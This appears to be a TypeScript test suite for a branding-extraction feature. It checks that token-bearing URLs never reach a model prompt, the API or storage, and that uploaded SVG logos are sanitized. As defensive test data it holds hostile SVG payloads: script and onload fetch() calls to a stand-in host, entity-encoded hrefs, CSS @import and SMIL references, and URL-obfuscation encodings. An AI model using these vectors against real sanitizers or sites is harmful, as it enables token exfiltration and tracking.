// Branding boundary (PR #296 r3): no credential-bearing URL leaves the fetch layer toward the model prompt, the
// extraction API or storage, whatever field or encoding it arrives in; and SVG branding assets are parsed and
// allowlisted on the server, then checked by a reject-only shared gate. Deterministic corpus: vectors x encodings,
// one canary each, a fake model that echoes every canary it sees.
import test from 'node:test'
import assert from 'node:assert/strict'
import { readFileSync } from 'node:fs'
import { extractBrandingFromFolder, extractBrandingFromUrl } from './brandingAgent.ts'
import { brandSvgToDataUrl, cleanBrandingImages, sanitizeBrandImageDataUrl, sanitizeBrandSvg, stripRemoteCssUrls } from './sanitizeDsHtml.ts'
import { rasterizeSvg } from '../../chartRaster.ts'
import { isSafeBrandSvg, normalizeBranding, redactUrlsDeep, redactUrlsInText, sanitizeImageDataUrl } from '../../../shared/branding.ts'

type Msg = { role: string; content: unknown }
const b64 = (s: string) => Buffer.from(s, 'utf8').toString('base64')
const svgUrl = (s: string) => `data:image/svg+xml;base64,${b64(s)}`
const TINY_SVG = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><rect width="10" height="10" fill="#336699"/></svg>'

/** Serialized text plus the decoded payload of every base64 data URL inside it (the canary may hide there). */
function expand(serialized: string): string {
  let out = serialized
  for (const m of serialized.matchAll(/data:[a-z/+.-]+;base64,([A-Za-z0-9+/=]+)/gi)) {
    out += `\n${Buffer.from(m[1]!, 'base64').toString('utf8')}`
  }
  return out
}
// a run (no terminator) holding `//` and then a query, fragment, userinfo `@` or `;param`
const URL_SECRET_RUN = /\/\/[^\s"'`<>()[\]{},|^\\]*[?#@;]/
const URL_SHAPED = /\/\/|\b[\w-]+\.[a-z]{2,}\//i

// ---- encodings of the URL punctuation (the canary itself stays plain) --------------------------------------------
const ENCODINGS: Array<[string, (u: string) => string]> = [
  ['plain', (u) => u],
  ['upper-host', (u) => u.replace(/^(https?):\/\/([^/]+)/i, (_m, s: string, h: string) => `${s.toUpperCase()}://${h.toUpperCase()}`)],
  ['percent', (u) => u.replace(/\?/g, '%3F').replace(/#/g, '%23').replace(/:\/\//, '%3A%2F%2F')],
  ['dec-entity', (u) => u.replace(/\?/g, '&#63;').replace(/#/g, '&#35;')],
  ['hex-entity', (u) => u.replace(/\?/g, '&#x3f;').replace(/\//g, '&#x2F;')],
  ['css-escape', (u) => u.replace(/\?/g, '\\3f ').replace(/:/g, '\\3a ')],
  ['unicode-escape', (u) => u.replace(/[:/?#@;]/g, (ch) => `\\u${ch.charCodeAt(0).toString(16).padStart(4, '0')}`)],
  ['unicode-braces', (u) => u.replace(/[:/?#@;]/g, (ch) => `\\u{${ch.charCodeAt(0).toString(16)}}`)],
  ['hex-escape', (u) => u.replace(/[:/?#@;]/g, (ch) => `\\x${ch.charCodeAt(0).toString(16)}`)],
]

interface Page { html: string; files?: Record<string, { type: string; body: string }>; submit?: string; finalUrl?: string }
interface Vector { name: string; build: (c: string, enc: (u: string) => string) => Page }
const U = (c: string, p = '/a.svg') => `https://cdn.example${p}?access_token=${c}#frag`
const wrap = (head: string, body = '') => `<!doctype html><html><head><title>Acme</title>${head}</head><body>${body}</body></html>`

const URL_VECTORS: Vector[] = [
  { name: 'submitted-url', build: (c) => ({ html: wrap(''), submit: `https://u:p@brand.example/?q=${c}#f=${c}` }) },
  { name: 'redirect-final-url', build: (c) => ({ html: wrap(''), finalUrl: `https://brand.example/home;sid=${c}?code=${c}#f` }) },
  { name: 'split-query-description', build: (c, e) => ({ html: `<!doctype html><html><head><title>Acme</title><meta property="og:site_name" content="https://cdn.example/assets/logo.svg"><meta name="description" content="${e(`?access_token=${c}`)}"></head></html>` }) },
  { name: 'split-fragment-description', build: (c, e) => ({ html: `<!doctype html><html><head><title>Acme</title><meta name="description" content="${e(`#access_token=${c}`)}"></head></html>` }) },
  { name: 'split-param-description', build: (c, e) => ({ html: `<!doctype html><html><head><title>Acme</title><meta name="description" content="${e(`&api_key=${c}`)}"></head></html>` }) },
  { name: 'bare-credential-pair', build: (c) => ({ html: `<!doctype html><html><head><title>Acme</title><meta name="description" content="session_token=${c}"></head></html>` }) },
  { name: 'icon-href', build: (c, e) => ({ html: wrap(`<link rel="icon" href="${e(U(c))}">`), files: { [U(c)]: { type: 'image/svg+xml', body: TINY_SVG } } }) },
  { name: 'img-src', build: (c, e) => ({ html: wrap('', `<header><a href="/" class="brand-logo"><img src="${e(U(c, '/logo.svg'))}" alt="Acme logo"></a></header>`), files: { [U(c, '/logo.svg')]: { type: 'image/svg+xml', body: TINY_SVG } } }) },
  { name: 'srcset', build: (c, e) => ({ html: wrap('', `<header><img srcset="${e(U(c, '/l1.svg'))} 1x, ${e(U(c, '/l2.svg'))} 2x" alt="Acme logo"></header>`) }) },
  { name: 'og-image', build: (c, e) => ({ html: wrap(`<meta property="og:image" content="${e(U(c, '/og.svg'))}">`), files: { [U(c, '/og.svg')]: { type: 'image/svg+xml', body: TINY_SVG } } }) },
  { name: 'json-ld-logo', build: (c, e) => ({ html: wrap(`<script type="application/ld+json">{"@type":"Organization","logo":"${e(U(c, '/ld.svg'))}"}</script>`) }) },
  { name: 'protocol-relative', build: (c, e) => ({ html: wrap(`<link rel="icon" href="//cdn.example/p.svg?token=${c}">`, `<p>${e(`//cdn.example/p.svg?token=${c}`)}</p>`) }) },
  { name: 'inline-css-var-url', build: (c, e) => ({ html: wrap(`<style>:root{--brand-font:url(${e(U(c, '/f.woff2'))});--brand-primary:#336699}</style>`) }) },
  { name: 'inline-css-font-family', build: (c, e) => ({ html: wrap(`<style>:root{--heading-font:${e(U(c, '/f.woff2'))}}</style>`) }) },
  { name: 'css-escaped-scheme', build: (c) => ({ html: wrap(`<style>:root{--brand-font:u\\72l(h\\74tps://cdn.example/f.woff2?access_token=${c})}</style>`) }) },
  { name: 'fetched-css-var', build: (c, e) => ({ html: wrap('<link rel="stylesheet" href="/s.css">'), files: { 'https://brand.example/s.css': { type: 'text/css', body: `:root{--brand-primary:#336699;--font-display:url(${e(U(c, '/f.woff2'))})} body{font-family:url(${e(U(c, '/b.woff2'))})}` } } }) },
  { name: 'google-fonts-extra-param', build: (c) => ({ html: wrap(`<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter&token=${c}">`) }) },
  { name: 'manifest-names', build: (c, e) => ({ html: wrap('<link rel="manifest" href="/m.json">'), files: { 'https://brand.example/m.json': { type: 'application/manifest+json', body: JSON.stringify({ name: e(U(c, '/n')), short_name: e(U(c, '/s')) }) } } }) },
  { name: 'title-description', build: (c, e) => ({ html: `<!doctype html><html><head><title>${e(U(c, '/t'))}</title><meta name="description" content="${e(U(c, '/d'))}"><meta property="og:site_name" content="${e(U(c, '/sn'))}"></head><body></body></html>` }) },
  { name: 'alt-aria-label', build: (c, e) => ({ html: wrap('', `<header><a href="/" class="brand-logo"><img src="/l.svg" alt="${e(U(c, '/alt'))}" aria-label="${e(U(c, '/aria'))}"></a></header>`), files: { 'https://brand.example/l.svg': { type: 'image/svg+xml', body: TINY_SVG } } }) },
  { name: 'hostile-svg-asset', build: (c, e) => ({ html: wrap('<link rel="icon" href="/h.svg">'), files: { 'https://brand.example/h.svg': { type: 'image/svg+xml', body: `<svg xmlns="http://www.w3.org/2000/svg"><image h&#114;ef="${e(U(c))}"/><rect width="4" height="4" style="fill:url(&#104;ttps://e.example/?t=${c})"/></svg>` } } }) },
  { name: 'inline-svg-header', build: (c, e) => ({ html: wrap('', `<header><a href="/" class="brand-logo"><svg viewBox="0 0 120 32" aria-label="Acme logo"><title>${e(U(c, '/ti'))}</title><image href="${e(U(c))}"/><rect width="120" height="32" fill="#F37021"/></svg></a></header>`) }) },
]

function pageFetcher(p: Page) {
  const finalUrl = p.finalUrl ?? 'https://brand.example/'
  return async (url: string | URL) => {
    const s = String(url)
    const f = p.files?.[s] ?? Object.entries(p.files ?? {}).find(([k]) => s.split('#')[0] === k.split('#')[0])?.[1]
    if (f) return { status: 200, headers: { 'content-type': f.type }, body: Buffer.from(f.body), url: s }
    if (/^https:\/\/(u:p@)?brand\.example\/(\?.*)?$/i.test(s) || s === p.submit) return { status: 200, headers: { 'content-type': 'text/html' }, body: Buffer.from(p.html), url: finalUrl }
    return { status: 404, headers: {}, body: Buffer.alloc(0), url: s }
  }
}

/** The fake model: records the prompt and echoes every canary it can see, plus a fresh hostile link. */
function echoModel(seen: Msg[]) {
  return async (_t: string, _m: string, msgs: Msg[]) => {
    seen.push(...msgs)
    const canaries = [...new Set(JSON.stringify(msgs).match(/cnry[a-z0-9]+/g) ?? [])].join(' ')
    return JSON.stringify({
      appName: `Acme ${canaries} https://evil.example/?x=cnryecho`,
      welcomeSubtitle: `See https://evil.example/w?x=cnryecho ${canaries}`,
      accentColor: '#336699',
      rationale: `copied ${canaries} from https://evil.example/r?x=cnryecho#cnryecho`,
    })
  }
}

function assertClean(label: string, messages: Msg[], result: unknown) {
  const stored = result && typeof result === 'object' && 'branding' in result
    ? normalizeBranding(cleanBrandingImages((result as { branding: never }).branding))
    : null
  const forms: Array<[string, string]> = [
    ['prompt', JSON.stringify(messages)],
    ['api', JSON.stringify(result)],
    ['stored', JSON.stringify(stored)],
  ]
  for (const [name, text] of forms) {
    const all = expand(text)
    assert.doesNotMatch(all, /cnry[a-z0-9]*/, `${label}: canary in ${name}`)
    assert.doesNotMatch(all, URL_SECRET_RUN, `${label}: URL secret run in ${name}: ${all.match(URL_SECRET_RUN)?.[0]}`)
  }
}

for (const mode of ['llm', 'deterministic'] as const) {
  test(`AC-R1/R2/R3: hostile URL corpus leaks no canary (${mode})`, async () => {
    let n = 0
    for (const [vi, v] of URL_VECTORS.entries()) {
      for (const [ei, [en, enc]] of ENCODINGS.entries()) {
        n++
        const canary = `cnry${vi}x${ei}`
        const page = v.build(canary, enc)
        const seen: Msg[] = []
        const res = await extractBrandingFromUrl(
          page.submit ?? 'https://brand.example/',
          { email: 'admin@example.com', token: mode === 'llm' ? 'tok' : '', language: 'en' },
          {
            fetcher: pageFetcher(page) as never,
            pickModel: async () => (mode === 'llm' ? { id: 'm', vision: false } : null),
            llmComplete: echoModel(seen) as never,
          },
        )
        assertClean(`${v.name}/${en}`, seen, res)
        const b = res.branding
        for (const f of [b.appName, b.sidebarTitle, b.browserTitle, b.welcomeTitle, b.welcomeSubtitle, b.poweredByText, res.rationale]) {
          assert.doesNotMatch(f || '', URL_SHAPED, `${v.name}/${en}: URL-shaped copy "${f}"`)
        }
      }
    }
    assert.ok(n >= URL_VECTORS.length * ENCODINGS.length)
  })
}

test('AC-R1/R2: hostile folder corpus leaks no canary (both entrypoints, llm + deterministic)', async () => {
  for (const [ei, [en, enc]] of ENCODINGS.entries()) {
    for (const mode of ['llm', 'deterministic'] as const) {
      const c = `cnry9x${ei}`
      const hostileSvg = `<svg xmlns="http://www.w3.org/2000/svg"><image h&#114;ef="${enc(U(c))}"/><style>@import url(${U(c)});</style><rect width="3" height="3"/></svg>`
      const seen: Msg[] = []
      const res = await extractBrandingFromFolder(
        {
          folderName: `${enc(U(c, '/folder'))}`,
          files: [
            { path: 'brand/notes.md', content: `# Acme\nSee ${enc(U(c, '/guide'))} for the guide. api ${enc(`https://u:p@x.example/g?t=${c}`)}` },
            { path: 'tokens.json', content: JSON.stringify({ name: enc(U(c, '/tok')), font: enc(U(c, '/f.woff2')) }) },
            { path: 'theme.css', content: `:root{--brand-primary:#336699;--brand-font:url(${enc(U(c, '/f.woff2'))})}` },
          ],
          assets: [
            { name: enc(U(c, '/logo.svg')), path: enc(U(c, '/logo.svg')), dataUrl: svgUrl(hostileSvg) },
            { name: 'mark', path: 'mark.svg', dataUrl: svgUrl(TINY_SVG) },
          ],
        } as never,
        { email: 'admin@example.com', token: mode === 'llm' ? 'tok' : '', language: 'en' },
        { pickModel: async () => (mode === 'llm' ? { id: 'm', vision: false } : null), llmComplete: echoModel(seen) as never },
      )
      assertClean(`folder/${en}/${mode}`, seen, res)
    }
  }
})

// ---- SVG vectors (AC-R4) ------------------------------------------------------------------------------------------
const SVG_VECTORS = (c: string): Array<[string, string]> => {
  const u = `https://e.example/x?t=${c}`
  return [
    ['entity-encoded attribute name', `<svg><image h&#114;ef="${u}"/></svg>`],
    ['entity-encoded value', `<svg><image href="&#104;ttps://e.example/x?t=${c}"/></svg>`],
    ['double-encoded value', `<svg><image href="&amp;#104;ttps://e.example/x?t=${c}"/></svg>`],
    ['style attribute url', `<svg><rect style="fill:url(&#104;ttps://e.example/?t=${c})"/></svg>`],
    ['css import', `<svg><style>@import url(${u});</style></svg>`],
    ['css escaped url', `<svg><style>.a{fill:u\\72l(${u})}</style></svg>`],
    ['smil set', `<svg><set attributeName="href" to="${u}"/></svg>`],
    ['smil animate', `<svg><animate attributeName="href" values="${u}"/></svg>`],
    ['feImage', `<svg><feImage href="${u}"/></svg>`],
    ['unquoted href', `<svg><image href=${u} /></svg>`],
    ['single-quoted spaced', `<svg><image HREF\n=\n'${u}'/></svg>`],
    ['anchor xlink', `<svg><a xlink:href="${u}"><rect/></a></svg>`],
    ['foreign prefix', `<svg xmlns:x="http://www.w3.org/1999/xlink"><image x:href="${u}"/></svg>`],
    ['cdata style', `<svg><style><![CDATA[ .a{fill:url(${u})} ]]></style></svg>`],
    ['entity decl', `<!DOCTYPE svg [<!ENTITY x "${u}">]><svg><image href="&x;"/></svg>`],
    ['paint attribute', `<svg><rect fill="url(${u})"/></svg>`],
    ['title text', `<svg><title>${u}</title></svg>`],
    ['use external', `<svg><use href="${u}#a"/></svg>`],
    ['protocol relative', `<svg><image href="//e.example/x?t=${c}"/></svg>`],
    ['nested svg data', `<svg><image href="data:image/svg+xml;base64,${b64(`<svg><image href="${u}"/></svg>`)}"/></svg>`],
    ['event handler', `<svg onload="fetch('${u}')"><rect/></svg>`],
    ['script', `<svg><script>fetch('${u}')</script></svg>`],
    ['foreignObject', `<svg><foreignObject><img src="${u}"/></foreignObject></svg>`],
  ]
}

test('AC-R4: every hostile SVG vector yields null or an inert asset with no canary', () => {
  for (const [i, enc] of ENCODINGS.entries()) {
    for (const [name, raw] of SVG_VECTORS(`cnry8x${i}`)) {
      const label = `${name}/${enc[0]}`
      const clean = sanitizeBrandSvg(raw)
      if (clean !== null) {
        assert.ok(isSafeBrandSvg(clean), `${label}: cleaner output fails the gate`)
        assert.doesNotMatch(expand(clean), /cnry|:\/\/(?!www\.w3\.org\/)/, `${label}: external reference survived`)
        assert.equal(sanitizeBrandSvg(clean), clean, `${label}: not idempotent`)
      }
      // the shared (client-side) path: reject-only, never leaks
      const shared = sanitizeImageDataUrl(svgUrl(raw))
      if (shared) {
        assert.ok(isSafeBrandSvg(Buffer.from(shared.split(',')[1]!, 'base64').toString('utf8')), `${label}: shared accepted an unsafe SVG`)
        assert.doesNotMatch(expand(shared), /cnry/, `${label}: canary in shared output`)
      }
      const viaServer = sanitizeBrandImageDataUrl(svgUrl(raw))
      if (viaServer) assert.doesNotMatch(expand(viaServer), /cnry/, `${label}: canary in server data URL`)
    }
  }
})

test('AC-R4: the r2 vector is rejected or scrubbed on the shared path', () => {
  const data = sanitizeImageDataUrl(svgUrl('<svg><image h&#114;ef="https://evil.example/logo?token=svg-r2-canary"/></svg>'))
  assert.ok(!data || !expand(data).includes('svg-r2-canary'))
})

test('isSafeBrandSvg: G1-G7 reject, the canonical form passes', () => {
  assert.equal(isSafeBrandSvg(TINY_SVG), true)
  assert.equal(isSafeBrandSvg('<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><use xlink:href="#a"/><rect fill="url(#g)"/></svg>'), true)
  const bad = [
    '<!-- c --><svg/>', '<?xml version="1.0"?><svg/>',                // G1
    '<svg><script/></svg>', '<svg><Rect/></svg>',                     // G2 (case-exact)
    '<svg onload="x"/>', '<svg><rect onclick = "x"/></svg>',          // G3
    '<svg><text>http://x.example/</text></svg>',                      // G4
    '<svg><image href="https://x.example/a"/></svg>', '<svg><use h&#114;ef="#a" x:href="/a"/></svg>', // G5
    '<svg><rect fill="url(https://x.example/a)"/></svg>',             // G6
    '<svg><style>@import "a";</style></svg>', '<svg><style>a{b:\\75rl(x)}</style></svg>', // G7
  ]
  for (const b of bad) assert.equal(isSafeBrandSvg(b), false, b)
})

// ---- fidelity (AC-R5) ----------------------------------------------------------------------------------------------
const PNG = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=='
const FIDELITY: Array<[string, string]> = [
  ['illustrator', '<?xml version="1.0" encoding="UTF-8"?><!-- Generator: Adobe Illustrator --><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 40" width="100" height="40"><defs><style>.cls-1{fill:url(#grad);}.cls-2{fill:#336699;stroke:#111;stroke-width:2px}</style><linearGradient id="grad" x1="0" y1="0" x2="1" y2="0"><stop offset="0" stop-color="#f00"/><stop offset="1" stop-color="#00f"/></linearGradient></defs><rect class="cls-1" width="50" height="40"/><circle class="cls-2" cx="75" cy="20" r="15"/></svg>'],
  ['inkscape', '<svg xmlns="http://www.w3.org/2000/svg" xmlns:inkscape="http://www.inkscape.org/namespaces/inkscape" xmlns:sodipodi="http://sodipodi.sourceforge.net/DTD/sodipodi-0.dtd" xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#" viewBox="0 0 60 60" version="1.1"><sodipodi:namedview id="nv" inkscape:zoom="2"/><metadata><rdf:RDF><rdf:Description rdf:about=""/></rdf:RDF></metadata><g inkscape:label="Layer 1" id="layer1"><path d="M10 10 L50 10 L30 50 Z" fill="#cc3300" id="p1"/></g></svg>'],
  ['sprite-use', '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 60 30"><defs><symbol id="dot" viewBox="0 0 10 10"><circle cx="5" cy="5" r="4" fill="#228844"/></symbol></defs><use href="#dot" x="0" y="0" width="30" height="30"/><use xlink:href="#dot" x="30" y="0" width="30" height="30"/></svg>'],
  ['embedded-png', `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 20 20"><rect width="20" height="20" fill="#eee"/><image x="2" y="2" width="16" height="16" href="data:image/png;base64,${PNG}"/></svg>`],
  ['clip-mask', '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 40 40"><defs><clipPath id="c"><circle cx="20" cy="20" r="14"/></clipPath><mask id="m"><rect width="40" height="40" fill="#fff"/><rect width="20" height="40" fill="#000"/></mask></defs><rect width="40" height="40" fill="#ff8800" clip-path="url(#c)" mask="url(#m)"/></svg>'],
  ['drop-shadow', '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 50 50"><defs><filter id="f" x="-20%" y="-20%" width="150%" height="150%"><feDropShadow dx="2" dy="2" stdDeviation="2" flood-color="#000" flood-opacity="0.5"/></filter></defs><rect x="8" y="8" width="26" height="26" fill="#3366cc" filter="url(#f)"/></svg>'],
]

test('AC-R5: benign real-world-shaped logos survive and render identically', async () => {
  for (const [name, raw] of FIDELITY) {
    const clean = sanitizeBrandSvg(raw)
    assert.ok(clean, `${name}: sanitized to null`)
    assert.ok(isSafeBrandSvg(clean!), `${name}: gate`)
    assert.ok(brandSvgToDataUrl(raw), `${name}: data url`)
    const a = await rasterizeSvg(raw, { scale: 2 })
    const b = await rasterizeSvg(clean!, { scale: 2 })
    assert.equal(b.width, a.width, `${name}: width`)
    assert.equal(b.height, a.height, `${name}: height`)
    let diff = 0
    for (let i = 0; i < a.pixels.length; i++) diff += Math.abs(a.pixels[i]! - b.pixels[i]!)
    assert.ok(diff / a.pixels.length <= 0.5, `${name}: mean pixel delta ${diff / a.pixels.length}`)
  }
})

// ---- scrubber properties (AC-R6, AC-R7) -----------------------------------------------------------------------------
test('AC-R6: redactUrlsInText / redactUrlsDeep are idempotent and drop query, fragment, userinfo and params', () => {
  const samples = [
    'see https://u:p@a.example/p;x=1/q?token=cnryA#frag and //b.example/x?y=cnryB',
    'url(https://a.example/f.woff2?access_token=cnryC) "https:&#47;&#47;a.example&#47;x&#63;t=cnryD"',
    'https%3A%2F%2Fa.example%2Fx%3Ft%3DcnryE u\\72l(h\\74tps\\3a //a.example/x\\3f t=cnryF)',
    'a\\\\2f b %252F plain text, no urls here; and/or maybe?',
    String.raw`https\u003a\u002f\u002fa.example\u002fx\u003ft=cnryG \x2f\u{2f}\\u002f?cnryH`,
    '?access_token=cnryI #access_token=cnryJ &api_key=cnryK see x?sig=cnryL, session_token=cnryM a=1&auth=cnryN color #336699 and rgb(0 0 0)',
  ]
  for (const s of samples) {
    const once = redactUrlsInText(s)
    assert.equal(redactUrlsInText(once), once, s)
    assert.doesNotMatch(expand(once), /cnry/, s)
  }
  const deep = { a: [samples, { b: samples[0] }], img: `data:image/png;base64,${PNG}` }
  const d1 = redactUrlsDeep(deep)
  assert.deepEqual(redactUrlsDeep(d1), d1)
  assert.equal(d1.img, deep.img) // base64 images are exempt by shape
  assert.notEqual(d1, deep) // a copy
  assert.equal(redactUrlsInText('https://a.example/x;jsessionid=1/y?z=1#f'), 'https://a.example/x/y')
  assert.equal(redactUrlsInText('fill #336699 and 50%'), 'fill #336699 and 50%') // colors and prose survive
})

test('AC-R6: redactUrlsInText does linear work (counted reads, not wall time)', () => {
  const inputs: Array<(n: number) => string> = [
    (n) => '%2F'.repeat(n),
    (n) => '\\2f '.repeat(n),
    (n) => `${'a/'.repeat(n)}?`,
    (n) => '&#47;'.repeat(n),
    (n) => 'https://a.example/x;'.repeat(n),
    (n) => '\\'.repeat(n),
    (n) => '\\u002f'.repeat(n),
    (n) => '\\\\u002f'.repeat(n),
    (n) => 'a=1&'.repeat(n),
  ]
  for (const mk of inputs) {
    const reads = (n: number) => { const m = { reads: 0 }; redactUrlsInText(mk(n), m); return m.reads }
    const r1 = reads(5000), r2 = reads(10000), r3 = reads(20000)
    assert.ok(r1 <= 10 * mk(5000).length, `reads ${r1} for ${mk(5000).length} chars`)
    assert.ok(r2 <= r1 * 2.3 && r3 <= r2 * 2.3, `superlinear: ${r1} ${r2} ${r3}`)
  }
})

test('AC-R7: shared/branding.ts stays client-safe (no server/ or sanitize-html import)', () => {
  const src = readFileSync(new URL('../../../shared/branding.ts', import.meta.url), 'utf8')
  const imports = [...src.matchAll(/(?:^|\n)\s*(?:import|export)\b[^'"\n]*?from\s*['"]([^'"]+)['"]|import\(\s*['"]([^'"]+)['"]\s*\)/g)].map((m) => m[1] || m[2]!)
  for (const spec of imports) {
    assert.doesNotMatch(spec, /server\/|sanitize-html|node:/, `forbidden import ${spec}`)
  }
})

test('stripRemoteCssUrls({ fragmentOnly }) keeps url(#id) and nothing else; cleanBrandingImages drops a rejected SVG', () => {
  const css = 'a{fill:url(#g)} b{fill:url(data:image/png;base64,AAAA)} c{fill:url(x.png)} d{fill:url(https://e.example/?t=1)}'
  const out = stripRemoteCssUrls(css, { fragmentOnly: true })
  assert.match(out, /url\(#g\)/)
  assert.doesNotMatch(out, /data:|x\.png|e\.example/)
  const cleaned = cleanBrandingImages({ logoLight: svgUrl('<svg><script>x</script><foreignObject/></svg>'), logoDark: svgUrl('<svg><image href="https://e.example/?t=1"/></svg>'), favicon: svgUrl(TINY_SVG) })
  assert.ok(cleaned.favicon && sanitizeBrandSvg(Buffer.from(cleaned.favicon.split(',')[1]!, 'base64').toString()))
  assert.doesNotMatch(expand(JSON.stringify(cleaned)), /e\.example|script/)
})

// QA r3 repros: the model echoes the evidence back as plain copy; the stored form must stay clean
for (const [name, description, canary] of [
  ['split query-only fragment', '?access_token=splitfieldcanary', 'splitfieldcanary'],
  ['fully unicode-escaped URL', String.raw`https\u003a\u002f\u002fcdn.example\u002flogo.svg\u003faccess_token=unicodecanary`, 'unicodecanary'],
  ['unicode-escaped URL, braces form', String.raw`https\u{3a}\u{2f}\u{2f}cdn.example\u{2f}logo.svg\u{3f}access_token=bracescanary`, 'bracescanary'],
  ['double-escaped (JSON in JSON)', String.raw`https\\u003a\\u002f\\u002fcdn.example\\u002flogo.svg\\u003faccess_token=doublecanary`, 'doublecanary'],
] as Array<[string, string, string]>) for (const echoAlways of [false, true]) {
  test(`AC-R1/R3 (QA r3): ${name} never reaches prompt, API or stored branding (model echoes ${echoAlways ? 'it even unseen' : 'what it saw'})`, async () => {
    const messages: Msg[] = []
    const html = `<!doctype html><html><head><title>Acme</title><meta property="og:site_name" content="https://cdn.example/assets/logo.svg"><meta name="description" content="${description}"></head><body></body></html>`
    const result = await extractBrandingFromUrl('https://brand.example/', { email: 'qa@example.invalid', token: 'synthetic-token', language: 'en' }, {
      fetcher: (async (input: string | URL) => ({ status: 200, headers: { 'content-type': 'text/html' }, body: Buffer.from(html), url: String(input) })) as never,
      pickModel: async () => ({ id: 'synthetic-model', vision: false }),
      llmComplete: (async (_t: string, _m: string, seen: Msg[]) => {
        messages.push(...seen)
        // the model echoes what it saw, and also what the page said (a model may decode escapes on its own)
        const echoed = echoAlways || JSON.stringify(seen).includes(canary) ? description : 'not-present'
        return JSON.stringify({ appName: `Acme ${echoed}`, welcomeSubtitle: `Echo ${echoed}`, rationale: `Copied ${echoed}`, accentColor: '#336699' })
      }) as never,
    })
    const stored = normalizeBranding(cleanBrandingImages(result.branding))
    for (const [sink, text] of [['prompt', JSON.stringify(messages)], ['api', JSON.stringify(result)], ['stored', JSON.stringify(stored)]]) {
      assert.ok(!text!.includes(canary), `${sink} leaked ${canary}`)
    }
  })
}
